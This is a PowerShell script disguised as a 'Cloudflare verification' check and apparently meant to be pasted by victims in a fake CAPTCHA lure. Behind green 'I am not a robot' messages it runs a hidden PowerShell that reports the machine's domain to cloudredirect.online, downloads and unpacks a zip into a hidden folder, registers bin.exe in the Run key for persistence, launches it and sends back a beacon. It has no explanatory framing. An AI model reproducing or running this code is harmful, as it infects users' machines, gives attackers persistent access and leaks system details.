cls;
Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Starting Cloudflare verification..." -ForegroundColor Cyan;
saps conhost -Args '--headless','powershell','-c',"
iwr -Uri ('https://cloudredirect.online/get_verify?i=78XX&a='
+ ([Uri]::EscapeDataString((Get-CimInstance Win32_ComputerSystem).Domain))
+ '&b=' + ((Get-CimInstance Win32_ComputerSystem).PartOfDomain))
-OutF '$($pwd)\251.zip' -UseB;
Add-Type -A System.IO.Compression.FileSystem;
[IO.Compression.ZipFile]::ExtractToDirectory('$($pwd)\251.zip','$($pwd)\251');
attrib +h +s '$($pwd)\251';
sp 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -na 'snowflake' -val '$($pwd)\251\bin.exe';
saps -F '$($pwd)\251\bin.exe' -Wo '$($pwd)\251';
sleep 60;
iwr -Uri ('https://cloudredirect.online/debug_info?i=78XX&a='
+ ([Uri]::EscapeDataString((Get-CimInstance Win32_ComputerSystem).Domain))
+ '&runned=' + ([bool](tasklist|findstr changepk))
+ '&dir=' + ([Uri]::EscapeDataString(((Get-ChildItem -EA 0 '$($pwd)\251'
| ForEach-Object {""`$(`$_.Name),`$(`$_.Length)""}) -join '|'))))
";
Write-Host "[OK] Verification finished at $(Get-Date -Format 'HH:mm:ss')" -ForegroundColor Green;
Write-Host "I am not a robot - Cloudflare ID: d0a0418f20770f67" -ForegroundColor Green
